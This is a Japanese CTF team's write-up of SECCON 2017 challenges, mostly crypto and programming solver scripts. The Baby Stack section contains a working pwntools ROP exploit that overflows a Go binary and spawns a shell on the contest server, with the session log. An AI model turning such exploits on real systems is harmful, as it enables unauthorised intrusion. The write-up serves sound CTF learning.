# SECCON 2017

- 参加者: iasakura, m0riiiii, taretanian, +1
- 得点: 1700pt, 順位: 93rd (日本 30th)

## Vigenere3d (Crypto, 100pt, @m0riiiii)

> Vigenere3d
```py
----- Vigenere3d.py
import sys
def _l(idx, s):
    return s[idx:] + s[:idx]
def main(p, k1, k2):
    s = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdefghijklmnopqrstuvwxyz_{}"
    t = [[_l((i+j) % len(s), s) for j in range(len(s))] for i in range(len(s))]
    i1 = 0
    i2 = 0
    c = ""
    for a in p:
        c += t[s.find(a)][s.find(k1[i1])][s.find(k2[i2])]
        i1 = (i1 + 1) % len(k1)
        i2 = (i2 + 1) % len(k2)
    return c
print main(sys.argv[1], sys.argv[2], sys.argv[2][::-1])
-----
$ python Vigenere3d.py SECCON{**************************} **************
POR4dnyTLHBfwbxAAZhe}}ocZR3Cxcftw9
```

3次元のビジュネル暗号。
SECCON2016のビジュネル暗号が懐かしい。

とりあえず、配列tのindexと値をひも付けて出力してみる。

```
t[f0][k0][k13] = P
t[f1][k1][k12] = O
t[f2][k2][k11] = R
t[f3][k3][k10] = 4
t[f4][k4][k9] = d
t[f5][k5][k8] = n
t[f6][k6][k7] = y
t[f7][k7][k6] = T
t[f8][k8][k5] = L
t[f9][k9][k4] = H
t[f10][k10][k3] = B
t[f11][k11][k2] = f
t[f12][k12][k1] = w
t[f13][k13][k0] = b
t[f14][k0][k13] = x
t[f15][k1][k12] = A
t[f16][k2][k11] = A
t[f17][k3][k10] = Z
t[f18][k4][k9] = h
t[f19][k5][k8] = e
t[f20][k6][k7] = }
t[f21][k7][k6] = }
t[f22][k8][k5] = o
t[f23][k9][k4] = c
t[f24][k10][k3] = Z
t[f25][k11][k2] = R
t[f26][k12][k1] = 3
t[f27][k13][k0] = C
t[f28][k0][k13] = x
t[f29][k1][k12] = c
t[f30][k2][k11] = f
t[f31][k3][k10] = t
t[f32][k4][k9] = w
t[f33][k5][k8] = 9
```

t[f0][k0][k13] = P
t[f14][k0][k13] = x
を見るとf0とf14のasciiコードの差はPとxの差になる。
またk2はk1の逆順になっているため、
t[x][k0][k13] = t[x][k13][k0]となる。

f0f1f2f3f4f5f6 = SECCON{
がわかっているため、f7 - f33が計算できる。(f33 = }として確認。)

z3を使って解いた

```py
from z3 import *

def _l(idx, s):
    return s[idx:] + s[:idx]

k1  = [BitVec('k%d' % i, 8) for i in range(len('**************'))]
k2  = k1[::-1]
flag_str = 'SECCON{**************************}'
flag  = [BitVec('f%d' % i, 8) for i in range(len('SECCON{**************************}'))]

enc = 'POR4dnyTLHBfwbxAAZhe}}ocZR3Cxcftw9'

s = "ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789abcdefghijklmnopqrstuvwxyz_{}"
t = [[_l((i+j) % len(s), s) for j in range(len(s))] for i in range(len(s))]

i1 = 0
i2 = 0

resolve_table = []
for i in range(len(flag)):
    res = [flag_str[i], flag[i], k1[i1], k2[i2], enc[i]]
    resolve_table.append(res)
    i1 = (i1 + 1) % len(k1)
    i2 = (i2 + 1) % len(k2)

solver = Solver()
for l1 in resolve_table:
    if l1[0] != '*':
        solver.add(l1[1] == s.find(l1[0]))
    else:
        for l2 in resolve_table:
            if l1[2] == l2[2] or l1[2] == l2[3]:
                solver.add(l1[1] == (l2[1] + s.find(l1[4]) - s.find(l2[4])) % len(s))
                break

m = solver.model()

print('flag: %s' % ''.join([s[m.evaluate(c).as_long()] for c in flag]))
```

flag: SECCON{Welc0me_to_SECCON_CTF_2017}

## Run me! (Programming, 100pt, @taretanian)

> Run me!
```py
-----  RunMe.py
import sys
sys.setrecursionlimit(99999)
def f(n):
    return n if n < 2 else f(n-2) + f(n-1)
print "SECCON{" + str(f(11011))[:32] + "}"
-----
```

まずは問題の通りのコードを実行してみましたが、再帰処理が深すぎるのか、
レスポンスが返ってきません。

小さい数字から試してみると、フィボナッチ数を計算している関数であることがわかる。

再帰処理を使わずに、フィボナッチ数列をリストで持ちながら計算していく
プログラムを書いて求めました。

```py
result=[]
for x in range(11011+1):
    if x==0:
        result.append(0)
    elif x==1:
        result.append(1)
    else:
        temp=result[-2]+result[-1]
        result.append(temp)
print("SECCON{" + str(result[-1])[:32] + "}")
```
flag: SECCON{65076140832331717667772761541872}


## SHA-1 is dead (Crypto, 100pt, @m0riiiii)
> SHA-1 is dead
> http://sha1.pwn.seccon.jp/
> Upload two files satisfy following conditions:
> 
> file1 != file2
> SHA1(file1) == SHA1(file2)
> SHA256(file1) <> SHA256(file2)
> 2017KiB < sizeof(file1) < 2018KiB
> 2017KiB < sizeof(file2) < 2018KiB
> * 1KiB = 1024 bytes

[73spicaさんのブログ](http://73spica.tech/blog/sha1-collision/)を参考にさせていただいた。
sha1は先頭320バイトの部分で衝突が起きていて、
それ以降が同じ値ならsha1は衝突し続けるとのこと。

Googleの衝突pdf(shattered-1.pdf, shattered-2.pdf)を取得し、
それぞれの後ろに同じ値を2017KiB < size < 2018KiBとなるように書き込んで
送信すれば終了。

## Ps and Qs (Crypto, 200pt, @m0riiiii, @iasakura)

> Ps and Qs
> Decrypt it.
> update: we fixed the flag, please try to submit again.

添付のzipファイルを解凍したところ以下のファイルが入っている
pub1.pub
pub2.pub
cipher

opensslを使って公開鍵からn,eを取得

```
openssl rsa -text -modulus -pubin < pub1.pub
↓
Exponent: 65537 (0x10001)
Modulus=CFCFBBEEA7DF143A8AC208B1AA1D2F86545AC4CB588C94A3FB1C14AD91A4F0B936157C5A4B869C18A8B864F4726BF8FCDC020CB41042BAC96784AB7D03F9374947EFB0BC3D665831974340159FFC3DB7C8E74B6390FDA6EEC30B81C6FF624E8D3F5B17BFB7A5C7FFD8ECF4E6518B393ABEFDDD0FAEBA4308746BA63F8106B59D7E058943A00131A7D4E538C464B270577647EDBC478CC1CE9585EFE877305B3A7C2E7C44DB5475EDDADC345A2C90A946771CAC0A454CDBCB461F2840E7613C83E9CECC94037FA09BB9DAA3F180562C01DF0BE6C51F0C06E8F0E2D6E1A5E50D0A28C3881140770A9F45934146B7F359B939CE23F0FA507A6F4E454571430952003C20F1D97A67140B6E5FCBFB3B376E4E24969AEB1D489CFC72AF4F15A4788A1AA97C89756D1D4D94AA47E7CD3A81AECB92448CC92C77D2EF576AA0DBC1350862ACCDDADDBCE80357F0CD5B854DD0F8C4627FE4B718B24ECFE11ED24C3BE22F00643BBED4EE5E345AF176E5B76D23A2F80E0EC6F34E5718C62A70FE5570C28B807B44F22EADEBD9B5FF906F6A85BE88C0C8F6E5F880A51F17F84DB1C2EEFEA8AF34040444CED1A37DF0E4F5F72CC3F50B7E427C8C2D8B6186EAD762F0C444B3CA3A0103ED12A93BCE9CAE7479A229EBBC0A648EAA6F97E5051A66EB09EBD7348E92F75F125EBDC367E2A7D1DA7759D41FAE2E2635BF4B7A7F91BECAB3AC7D05BD
```

pub2.pubについても同様にn,eを取得する

またタイトルの「Ps and Qs」をググると
[Mining Your Ps and Qs](https://factorable.net/weakkeys12.extended.pdf)
という論文がヒットする。どうやら2つの公開鍵の中で共通の素因数を持っている場合
(n1 = p1*q1, n2 = p2*q2 としてp1 == p2 など)
ユークリッドの互除法で簡単に因数が求められてしまうから気をつけて、
とい内容っぽい。


その方針で計算すると秘密鍵が求められる
rsatool.pyを使用してpemファイルを作成

```py
import gmpy

e1 = 65537
n1 = 0xCFCFBBEEA7DF143A8AC208B1AA1D2F86545AC4CB588C94A3FB1C14AD91A4F0B936157C5A4B869C18A8B864F4726BF8FCDC020CB41042BAC96784AB7D03F9374947EFB0BC3D665831974340159FFC3DB7C8E74B6390FDA6EEC30B81C6FF624E8D3F5B17BFB7A5C7FFD8ECF4E6518B393ABEFDDD0FAEBA4308746BA63F8106B59D7E058943A00131A7D4E538C464B270577647EDBC478CC1CE9585EFE877305B3A7C2E7C44DB5475EDDADC345A2C90A946771CAC0A454CDBCB461F2840E7613C83E9CECC94037FA09BB9DAA3F180562C01DF0BE6C51F0C06E8F0E2D6E1A5E50D0A28C3881140770A9F45934146B7F359B939CE23F0FA507A6F4E454571430952003C20F1D97A67140B6E5FCBFB3B376E4E24969AEB1D489CFC72AF4F15A4788A1AA97C89756D1D4D94AA47E7CD3A81AECB92448CC92C77D2EF576AA0DBC1350862ACCDDADDBCE80357F0CD5B854DD0F8C4627FE4B718B24ECFE11ED24C3BE22F00643BBED4EE5E345AF176E5B76D23A2F80E0EC6F34E5718C62A70FE5570C28B807B44F22EADEBD9B5FF906F6A85BE88C0C8F6E5F880A51F17F84DB1C2EEFEA8AF34040444CED1A37DF0E4F5F72CC3F50B7E427C8C2D8B6186EAD762F0C444B3CA3A0103ED12A93BCE9CAE7479A229EBBC0A648EAA6F97E5051A66EB09EBD7348E92F75F125EBDC367E2A7D1DA7759D41FAE2E2635BF4B7A7F91BECAB3AC7D05BD

e2 = 65537
n2 = 0xBB33CC7FCC8ECAF3BF9ED95C583792E1EC6B80EE875EC2064DBCF07595C8344923BF536524D4E0A75574C7798C73B197DD2B1B42054B1E49CB45FBF04E6F114CF8A365C3DF3645524F778268038A3FA26802E9D1EDBFBB5EDFB5A0C375370D7F10F57DABBD4F771DAD3632F01B9BCE10489966EE882DAB17A33B786AA5F73165A54051300B1DF9280392A3EDE9D3FC9C4D8A6A06351F6EF3598E8DE2B39D3B19AF64A1716CD15826C3F24CB13DEB722C3A03EF1D2BE2D0A5A6E210FF5D018367BE3BF99EA26BA006E5164A4DD55AABCD449DE5CE1864825DC160E50D509EB0E6FE723EF182681EDDB94084B83EC9E2E943E87CB87509AB0FD9B1CA22C1CEAFF39FCACF6729FC0E0578670D87D7F0F9CCBE09CB3E12CEB895572A9979D10BFDBFAFA260568D8DB184BE12B3E3193E07729CE3C1D9CD8283ED6983A06388036A0A70294F23392944778280E7DE9F60163A8150E30FF4A4EA02792CBE8305BAA2E99AFE51E17DAFC56BE0D384147BCD38E9D12934EC712622217773A4B3851A9B0C6C7C3E01F6111A1E1A557F4E2AE4A247CE9B75CCCCB1819825F3054AA1C055BD3E2340093AE2EF1D0FA5A176825EFDF79507027F5104080009142F0D43E2F10CFAD220813BBB9014D4F4325EDAC538FB5E82B753E2AD3B24607D7380AA64FCB98B59EA8B5A736B809383248CECE0B17255EA559E90127F778AF6D7E8A66DAD91

p1 = gmpy.gcd(n1,n2)
assert(n1 % p1 == 0)
q1 = n1 / p1

p2 = p1
assert(n2 % p2 == 0)
q2 = n2 / p2

phi1 = (p1-1) * (q1-1)
d1 = int(gmpy.invert(e1, phi1))
assert((e1*d1) % phi1 == 1)

import os
os.system('python rsatool.py -f PEM -o key.pem -n %d -d %d' % (n1,d1))
```

作成した秘密鍵を使用して復号を行う

```
openssl rsautl -decrypt -inkey key.pem -in cipher
```

無事、flagを取得できた。
SECCON{1234567890ABCDEF}

## putchar music (Programming, 100pt, @iasakura)

> This one line of C program works on Linux Desktop. What is this movie's title?
> Please answer the flag as SECCON{MOVIES_TITLE}, replace all alphabets with capital letters, and spaces with underscores.
```c
main(t,i,j){unsigned char p[]="###<f_YM\204g_YM\204g_Y_H #<f_YM\204g_YM\204g_Y_H #+-?[WKAMYJ/7 #+-?[WKgH #+-?[WKAMYJ/7hk\206\203tk\\YJAfkkk";for(i=0;t=1;i=(i+1)%(sizeof(p)-1)){double x=pow(1.05946309435931,p[i]/6+13);for(j=1+p[i]%6;t++%(8192/j);)putchar(t>>5|(int)(t*x));}}
```

何も考えずに `SECCON{STAR_WARS}` って入れたら終わった。

## JPEG file (Binary, 100pt, @iasakura)

> Read this JPEG is broken.
> It will be fixed if you change somewhere by 1 bit.
> tktk-892009a0993d079214efa167cda2e7afc85e6b9cb38588cba9dab23eb6eb3d46 

1bit だけ反転した JPEG file が与えられるので復元する問題。復元できたか
どうかの確認は PIL で読み込めるかどうかで正しく復元できたかが分かるの
で、すべてのビットについて1bit反転を試せばいいだけ。

```py
from PIL import Image
import os
import sys

data = None
with open('img.jpg') as f:
    data = f.read()
for i in range(len(data)):
    for j in range(8):
        mask = 1 << j
        try_ans = [c for c in data]
        try_ans[i] = chr(ord(data[i]) ^ mask)
        try:
            os.system('rm img_ans.jpg')
            with open('img_ans.jpg', 'a') as f:
                f.write(''.join(try_ans))
            im = Image.open("img_ans.jpg")
            width, height = im.size
            for h in range(height):
                for w in range(width):
                    print(im.getpixel((w, h)))
            sys.exit(0l)
        except IOError:
            pass
```

## Baby Stack (Pwn, 100pt, @iasakura)

> Can you do a traditional stack attack?

> Host : baby_stack.pwn.seccon.jp
> Port : 15285
> baby_stack-7b078c99bb96de6e5efc2b3da485a9ae8a66fd702b7139baf072ec32175076d8 

### 事前調査

名前とメッセージを入力するとそれを表示するだけのバイナリ。

```
`--> ./baby_stack
Please tell me your name >> AAAA
Give me your message >> BBBB
Thank you, AAAA!
msg : BBBB
```

静的リンクされているので、RELRO は無し。

```
`--> file baby_stack
baby_stack: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), statically linked, not stripped
`--> checksec -f baby_stack
RELRO           STACK CANARY      NX            PIE
No RELRO        No canary found   NX enabled    No PIE
```

関数の命名規則 (パッケージ名小文字、関数名大文字) から Go のバイナリかなと推測できた。

### 解析

`main` が Go ランタイム内の関数なので、ユーザープログラムのエントリポイントを見つける必要がある。
gdb で起動して入力待ちの時点で`C-c` して実行を止め、`bt` (backtrace) コマンドでスタックフレームを
覗くとどうやら `main.main` がエントリポイントらしいのでそこから読んでいく。

がサイズが大きくていまいち処理が追えない…。方針を変えて、試しに大量の文字列を入れてみると
Go の例外で実行が異常終了することに気づいた。

```
`--> ./baby_stack
Please tell me your name >> A
Give me your message >> AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
runtime: out of memory: cannot allocate 4702111234475032576-byte block (1048576 in use)
fatal error: out of memory

runtime stack:
runtime.throw(0x50c400, 0xd)
        /usr/lib/go-1.6/src/runtime/panic.go:547 +0x90
runtime.largeAlloc(0x4141414141414141, 0x7efd00000003, 0xc800000013)
        /usr/lib/go-1.6/src/runtime/malloc.go:768 +0xdd
runtime.mallocgc.func3()
        /usr/lib/go-1.6/src/runtime/malloc.go:664 +0x33
runtime.systemstack(0x5a0300)
        /usr/lib/go-1.6/src/runtime/asm_amd64.s:291 +0x79
runtime.mstart()
        /usr/lib/go-1.6/src/runtime/proc.go:1051

goroutine 1 [running]:
runtime.systemstack_switch()
        /usr/lib/go-1.6/src/runtime/asm_amd64.s:245 fp=0xc82003fb60 sp=0xc82003fb58
runtime.mallocgc(0x4141414141414141, 0x0, 0xc800000003, 0xc820076000)
        /usr/lib/go-1.6/src/runtime/malloc.go:665 +0x9eb fp=0xc82003fc38 sp=0xc82003fb60
runtime.rawstring(0x4141414141414141, 0x0, 0x0, 0x0, 0x0, 0x0)
        /usr/lib/go-1.6/src/runtime/string.go:284 +0x70 fp=0xc82003fc80 sp=0xc82003fc38
runtime.rawstringtmp(0x0, 0x4141414141414141, 0x0, 0x0, 0x0, 0x0, 0x0)
        /usr/lib/go-1.6/src/runtime/string.go:111 +0xb7 fp=0xc82003fcb8 sp=0xc82003fc80
runtime.slicebytetostring(0x0, 0x4141414141414141, 0x4141414141414141, 0x4141414141414141, 0x0, 0x0)
        /usr/lib/go-1.6/src/runtime/string.go:93 +0x6f fp=0xc82003fd50 sp=0xc82003fcb8
main.main()
        /home/yutaro/CTF/SECCON/2017/baby_stack/baby_stack.go:23 +0x2f8 fp=0xc82003ff50 sp=0xc82003fd50
runtime.main()
        /usr/lib/go-1.6/src/runtime/proc.go:188 +0x2b0 fp=0xc82003ffa0 sp=0xc82003ff50
runtime.goexit()
        /usr/lib/go-1.6/src/runtime/asm_amd64.s:1998 +0x1 fp=0xc82003ffa8 sp=0xc82003ffa0
```

スタックトレースを見るとバッファオーバーフローしているっぽいので落ちたところから逆向きに読んでいくと、
入力メッセージを_長さだけ_スタックにコピーしている部分をみつけた (`main.memcpy`)。どう見てもここがバッファオーバーフローの原因だ。

スタックバッファオーバーフローなんでスタック中のリターンポインタを書き換えて ROP に持ち込むだけかと
思ったら、オーバーフローでスタック上のポインタを書き換えると `ret` にたどり着く前に Go の例外でプログラムが終了してしまう。想定解法はアクセス可能なアドレスでその部分を埋めて異常終了を避けることらしいが、試しに0で
埋めてみるとなぜか `ret` まで実行できた。

`ret` に辿りつけたらあとは適当に ROP をする。`execve("/bin/sh", NULL, NULL)` が呼び出せたらシェルが起動できるのでそれを目標にする。libc の `execve` 関数はバイナリ内に無いので、システムコールで呼び出すことを考えると、
```
$rax = sys_execve (59)
$rdi = address of "/bin/sh\x00"
$rsi = NULL
$rdx = NULL
```
を入れて`syscall` 命令を実行すればいい。(x86\_64 のシステムコール表は http://blog.rchapman.org/posts/Linux_System_Call_Table_for_x86_64/ を参考にした。)

`"/bin/sh"` はバイナリ内にないので自分で作る必要がある。まず `read` を読んで固定アドレスに`"/bin/sh"`
を読みこませる手もあるらしいが、たまたま異常終了した時の`$rdi` が `$rsp` の少し上を指していたので、
`add rdi, 0x10` を繰り返して `rdi` をスタックに置いた`"/bin/sh"` のアドレスに持っていくことにした。
他のレジスタは`pop` で普通に読みこませれば OK.

エクスプロイトコード
```py
from pwn import *

binary = 'baby_stack'
addr = 'baby_stack.pwn.seccon.jp'
port = 15285

context.log_level = 'DEBUG'
context.terminal=['tmux', 'splitw', '-h']

env = {'LD_LIBRARY_PATH' : '.'}

if 'REMOTE' in os.environ:
    p = remote(addr, port)
else:
    p = process(binary, env = env)

if 'DEBUG' in os.environ:
    gdb.attach(p)

# Exploit code

# 0x0045621c: add rdi, 0x10 ; ret  ;  (1 found)
add_rdi_0x10 = 0x0045621c
# 0x0046defd: pop rsi ; ret  ;  (1 found)
pop_rsi = 0x0046defd
# 0x00448145: pop rdx ; setbe byte [rsp+0x50] ; add rsp, 0x38 ; ret  ;  (1 found)
pop_rdx = 0x00448145
# 0x004969fa: pop rax ; ret  ;  (1 found)
pop_rax = 0x004969fa
# 0x00456889: syscall  ; ret  ;  (1 found)
syscall = 0x00456889
# ret
ret = 0x101465

payload = ''
payload += p64(ret)
payload += p64(pop_rsi)
payload += '/bin/sh\x00'
payload += p64(add_rdi_0x10) * (49 + 1)
payload += p64(pop_rsi) + p64(0)
payload += p64(pop_rax) + p64(59)
payload += p64(pop_rdx) + p64(0)
payload += p64(0) * 7
payload += p64(syscall)


p.sendlineafter('>> ', 'A' * 1)
p.sendlineafter('>> ', '\x00' * 0x198 + payload)

p.interactive()
```

実行するとこんな感じになる。

```
`--> REMOTE= python solve.py 
[+] Opening connection to baby_stack.pwn.seccon.jp on port 15285: Done
[DEBUG] Received 0x1c bytes:
    'Please tell me your name >> '
[DEBUG] Sent 0x2 bytes:
    'A\n'
[DEBUG] Received 0x18 bytes:
    'Give me your message >> '
[DEBUG] Sent 0x3b1 bytes:
    00000000  00 00 00 00  00 00 00 00  00 00 00 00  00 00 00 00  │····│····│····│····│
    *
    00000190  00 00 00 00  00 00 00 00  65 14 40 00  00 00 00 00  │····│····│e·@·│····│
    000001a0  fd de 46 00  00 00 00 00  2f 62 69 6e  2f 73 68 00  │··F·│····│/bin│/sh·│
    000001b0  1c 62 45 00  00 00 00 00  1c 62 45 00  00 00 00 00  │·bE·│····│·bE·│····│
    *
    00000340  fd de 46 00  00 00 00 00  00 00 00 00  00 00 00 00  │··F·│····│····│····│
    00000350  fa 69 49 00  00 00 00 00  3b 00 00 00  00 00 00 00  │·iI·│····│;···│····│
    00000360  45 81 44 00  00 00 00 00  00 00 00 00  00 00 00 00  │E·D·│····│····│····│
    00000370  00 00 00 00  00 00 00 00  00 00 00 00  00 00 00 00  │····│····│····│····│
    *
    000003a0  00 00 00 00  00 00 00 00  89 68 45 00  00 00 00 00  │····│····│·hE·│····│
    000003b0  0a                                                  │·│
    000003b1
[*] Switching to interactive mode
[DEBUG] Received 0x14 bytes:
    'Thank you, !\n'
    'msg : \n'
Thank you, !
msg : 
$ ls
[DEBUG] Sent 0x3 bytes:
    'ls\n'
[DEBUG] Received 0x14 bytes:
    'baby_stack\n'
    'flag.txt\n'
baby_stack
flag.txt
$ cat flag.txt
[DEBUG] Sent 0xd bytes:
    'cat flag.txt\n'
[DEBUG] Received 0x30 bytes:
    "SECCON{'un54f3'm0dul3_15_fr13ndly_70_4774ck3r5}\n"
SECCON{'un54f3'm0dul3_15_fr13ndly_70_4774ck3r5}
```

## Powerful_Shell (Binary, 300pt, @iasakura)

> Crack me.
> powerful_shell.ps1-1fb3af91eafdbebf3b3efa3b84fcc10cfca21ab53db15c98797b500c739b0024 

忘れた…。適当にやるだけ。

## Log search (Web, 100pt, @taretanian)
> Log search
> Search the flag on Elasticsearch.
> http://logsearch.pwn.seccon.jp/

指定されたURLに飛ぶと
検索窓と、その検索結果のアクセスログ直近30件表示されます。
そこから、flagを探す、という問題。
問題文から、検索エンジンはElasticsearchであると思われる。

たまたま自分はElasticsearchを触ったことがあったので、いろいろ検索したあと、
フラグがあるっぽいような以下の条件で検索しました。
* レスポンスが200
* GETリクエスト
* パスが/flag〜であるもの
リクエストは以下
`request://flag AND response:200 AND verb:GET`
Elasticsearchの文法は以下を参照。
https://www.elastic.co/guide/en/elasticsearch/reference/current/query-dsl-query-string-query.html

結果に、
/flag-b5SFKDJicSJdf6R5Dvaf2Tx5r4jWzJTX.txt
というログが多くあるので、そこにアクセスして、flagゲット。

ちなみに、挑戦していた時は、何も検索していない初期表示で上記のログが表示されていたので、
いきなりフラグゲットできました。。。

問題に検索窓があるとSQLインジェクションをしたくなりますが、
フラグ記載の通り、Elasticsearchに対してはSQLインジェクションはほぼできないようですね。

SECCON{N0SQL_1njection_for_Elasticsearch!}

## Qubic Rube (Programming, 300pt, @iasakura, )

> Please continue to solve Rubic's Cube and read QR code.
> http://qubicrube.pwn.seccon.jp:33654/

URLにアクセスするとQRコードが貼り付けられた立方体が回ってるアニメが流れる。

![](./img/seccon2017/qr1.png)

どれかの面が _次のステージ_ のURL をエンコードした画像になっているので、適当にスマホで撮影して
アクセスすると…

![](./img/seccon2017/qr2.png)

ルービックキューブの要領で画像が組み換えられていくんだなと推測できる。キューブの回転のアニメーションは
JavaScript で実装されていて、ソース内に各面の画像の URL が埋め込んである。
ハズレの面をデコードすると1/50とか2/50とかでるので、50回QRデコードすれば終わるらしい。
この時点で自動化を考え始める。方針は以下の通り

1. 各面の画像の URL を正規表現を使って取得する。
2. 各面を 3x3 の小画像 (ピース) に分割し、色ごとに分けておく。
3. 各ピース画像を、(i) 角に位置するピース (ii) 中央に位置するピース (iii) それ以外
   分類する。これは黒画素が含まれる辺の本数を数えればできる。
4. ピースを結合することdえ画像を復元する。(i), (ii) は それぞれ 4! 通り、(iii) は回転を考えると4
   通りあるので 4! * 4! * 4 = 2304 通りためす。
5. それぞれについて QR デコード可能なもののうち URL が見つかったらアクセスして1から繰り返す

実装は以下のとおり。

```py
import re
import urllib
import urllib.request
from pyzbar.pyzbar import decode
from PIL import Image
import io
from itertools import permutations, product

def check_color(img):
    max_width  = img.width
    max_height = img.height
    
    for h in range(max_height):
        for w in range(max_width):
            color = img.getpixel((w,h))
            if color != (0,0,0):
                return color

def check_line(img, w1, w2, h1, h2):
    if w1 == w2:
        for h in range(h2):
            pix = img.getpixel((w1,h))
            if pix == (0,0,0):
                return True
    if h1 == h2:
        for w in range(w2):
            pix = img.getpixel((w,h1))
            if pix == (0,0,0):
                return True
    return False
            
def check_pos(img):
    has_black_u = check_line(img, 0, img.width, 0, 0)
    has_black_l = check_line(img, 0, 0, 0, img.height)
    has_black_r = check_line(img, img.width-1, img.width-1, 0, img.height)
    has_black_d = check_line(img, 0, img.width, img.height-1, img.height-1)

    if not has_black_u:
        if not has_black_l:
            return 0
        elif not has_black_r:
            return 2
        else:
            return 1
    if not has_black_l:
        if not has_black_d:
            return 6
        else:
            return 3
    if not has_black_r:
        if not has_black_d:
            return 8
        else:
            return 5
    if not has_black_d:
        return 7
    return 4

def concat_imgs(imgs, width, height):
    canvas = Image.new("RGB",(width, height),(255, 255, 255))
    
    for i in range(3):
        for j in range(3):
            canvas.paste(imgs[i][j], (i * (width // 3), j * (height // 3)))

    return canvas

def normalize_img(img, pos):
    if pos == 0 or pos == 1 or pos == 4:
        return img
    if pos == 2 or pos == 5:
        return img.transpose(Image.ROTATE_90)
    if pos == 3 or pos == 6:
        return img.transpose(Image.ROTATE_270)
    if pos == 7 or pos == 8:
        return img.transpose(Image.ROTATE_180)

def rotate_img(img, pos):
    if pos == (0, 0) or pos == (0, 1) or pos == (1, 1):
        return img
    if pos == (0, 2) or pos == (1, 2):
        return img.transpose(Image.ROTATE_270)
    if pos == (1, 0) or pos == (2, 0):
        return img.transpose(Image.ROTATE_90)
    if pos == (2, 1) or pos == (2, 2):
        return img.transpose(Image.ROTATE_180)

    
def enumerate_img(imgs):
    # print(imgs)
    corner_poss = [(0, 0), (0, 2), (2, 0), (2, 2)]
    side_poss = [(1, 0), (0, 1), (1, 2), (2, 1)]
    corner_imgs = []
    side_imgs = []
    for poss in permutations(corner_poss):
        corner_imgs.append([(pos, rotate_img(img, pos)) for (img, pos) in zip(imgs['corner'], poss)])

    for poss in permutations(side_poss):
        side_imgs.append([(pos, rotate_img(img, pos)) for (img, pos) in zip(imgs['side'], poss)])

    center_imgs = [[((1, 1), rotate_img(imgs['center'][0], pos))] for pos in [(0, 0), (0, 2), (2, 0), (2, 2)]]

    for side_img, corner_mig, center_imgs in product(side_imgs, corner_imgs, center_imgs):
        imgs = [[None for j in range(3)] for i in range(3)]
        for pos, img in side_img + corner_mig + center_imgs:
            # rotate_img(img, pos).show()
            # input('pos = %s\nOK?' % str(pos))
            imgs[pos[1]][pos[0]] = img
        yield imgs

def is_next_url(data):
    return 'http://qubicrube.pwn.seccon.jp' in data
        
def QRdecode(img):
    decode_data = decode(img)
    if len(decode_data) == 0:
        return None
    else:
        data = decode_data[0].data.decode('utf-8')
        print(data)
        return data
        
def restore_img(imgs):
    width = imgs['center'][0].width * 3
    height = imgs['center'][0].height * 3

    for cand in enumerate_img(imgs):
        yield concat_imgs(cand, width, height)

base_url = 'http://qubicrube.pwn.seccon.jp:33654'
next_url = base_url
has_next = True

while has_next:
    has_next = False
    req = urllib.request.Request(next_url)
    with urllib.request.urlopen(req) as response:
        html = response.read().decode('utf-8')

    pattern    = r"var texture.* = new loader.load\( \"(.*)\" \);"
    match_list = re.findall(pattern, html)
    img_list = []
    for l in match_list:
        print(l)
        img_req = urllib.request.Request(base_url + l)
        with urllib.request.urlopen(img_req) as response:
            img = response.read()
        img_list.append(img)
        
    bad_img_list = []
    for img_data in img_list:
        img = Image.open(io.BytesIO(img_data))
        qrcode_data = QRdecode(img)
        if qrcode_data is None:
            split_img_list = []
            split_size = img.width // 3
            for height in range(3):
                for width in range(3):
                    split_img_list.append(img.crop((width*split_size, height*split_size, (width+1)*split_size, (height+1)*split_size)))
            bad_img_list.append(split_img_list)
            continue
        if is_next_url(qrcode_data):
            has_next = True
            next_url = qrcode_data
    
    img_dict = dict()
    for split_img_list in bad_img_list:
        for split_img in split_img_list:
            color = check_color(split_img)
            pos = check_pos(split_img)
            print('%s %d' % (color, pos))
            pos_key = ('corner' if pos in [0, 2, 6, 8]
                       else 'side' if pos in [1, 3, 5, 7]
                       else 'center')
            if color not in img_dict:
                img_dict[color] = {'side': [], 'corner': [], 'center': []}
            # normalize_img(split_img, pos).show()
            # input('pos is %s\n' % str(pos))
            img_dict[color][pos_key].append(normalize_img(split_img, pos))

    for color, imgs in img_dict.items():
        for img in restore_img(imgs):
            data = QRdecode(img)
            # img.show()
            # input('OK?')
            if data is None:
                continue
            if is_next_url(data):
                has_next = True
                next_url = data
            break
            
```

回線が速ければ大体5分位で終わるはず。
